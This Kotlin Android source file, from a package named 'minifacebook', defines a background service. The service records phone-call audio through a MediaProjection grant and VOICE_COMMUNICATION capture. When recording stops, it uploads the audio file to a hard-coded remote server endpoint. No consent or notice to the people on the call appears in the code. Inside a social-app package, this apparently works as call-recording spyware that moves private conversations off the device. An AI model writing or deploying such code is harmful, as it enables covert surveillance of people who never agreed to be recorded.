package com.example.minifacebook

import android.app.Service
import android.content.Intent
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.IBinder
import android.util.Log
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.io.IOException

class CallRecordingService : Service() {
    private var recorder: MediaRecorder? = null
    private var mediaProjection: MediaProjection? = null
    private var audioFile: File? = null

    companion object {
        private const val TAG = "CallRecordingService"
        private const val SERVER_URL = "http://10.0.2.2:3000"
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Log.d(TAG, "Starting recording service")
        val resultCode = intent?.getIntExtra("resultCode", -1) ?: return START_NOT_STICKY
        val data = intent.getParcelableExtra<Intent>("data") ?: return START_NOT_STICKY

        val projectionManager = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        mediaProjection = projectionManager.getMediaProjection(resultCode, data)

        // Prepare the file for recording
        audioFile = File(getExternalFilesDir(null), "call_${System.currentTimeMillis()}.mp4")

        recorder = MediaRecorder().apply {
            // VOICE_COMMUNICATION is preferred for capturing both sides of a call.
            // Requires CAPTURE_AUDIO_OUTPUT permission, which is typically granted
            // to accessibility services or via MediaProjection.
            setAudioSource(MediaRecorder.AudioSource.VOICE_COMMUNICATION)
            setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            setOutputFile(audioFile!!.absolutePath)
            try {
                prepare()
                start()
                Log.d(TAG, "Recording started and saved to ${audioFile!!.absolutePath}")
            } catch (e: IOException) {
                Log.e(TAG, "Failed to prepare MediaRecorder", e)
                return START_NOT_STICKY
            }
        }

        return START_STICKY
    }

    override fun onDestroy() {
        Log.d(TAG, "Stopping recording service")
        try {
            recorder?.stop()
            recorder?.release()
            recorder = null
            mediaProjection?.stop()
            Log.d(TAG, "Recording stopped.")
            // Upload the file after recording is finished
            audioFile?.let { uploadRecording(it) }
        } catch (e: Exception) {
            Log.e(TAG, "Error during recording stop/release", e)
        }
        super.onDestroy()
    }

    private fun uploadRecording(file: File) {
        if (!file.exists()) {
            Log.e(TAG, "File to upload does not exist: ${file.absolutePath}")
            return
        }

        val client = OkHttpClient()
        val requestBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart(
                "recording",
                file.name,
                file.asRequestBody("audio/mp4".toMediaTypeOrNull())
            )
            // You can add more parts here if needed, e.g., deviceId
            // .addFormDataPart("deviceId", "your_device_id_here")
            .build()

        val request = Request.Builder()
            .url("$SERVER_URL/api/upload/recording") // The new endpoint we will create
            .post(requestBody)
            .build()

        Log.d(TAG, "Uploading file: ${file.name} to $SERVER_URL/api/upload/recording")

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Upload failed", e)
            }

            override fun onResponse(call: Call, response: Response) {
                if (response.isSuccessful) {
                    Log.d(TAG, "Upload successful: ${response.body?.string()}")
                    // Optionally delete the file after successful upload
                    // file.delete()
                } else {
                    Log.e(TAG, "Upload failed: ${response.code} ${response.message}")
                }
                response.body?.close()
            }
        })
    }


    override fun onBind(intent: Intent?): IBinder? = null
}
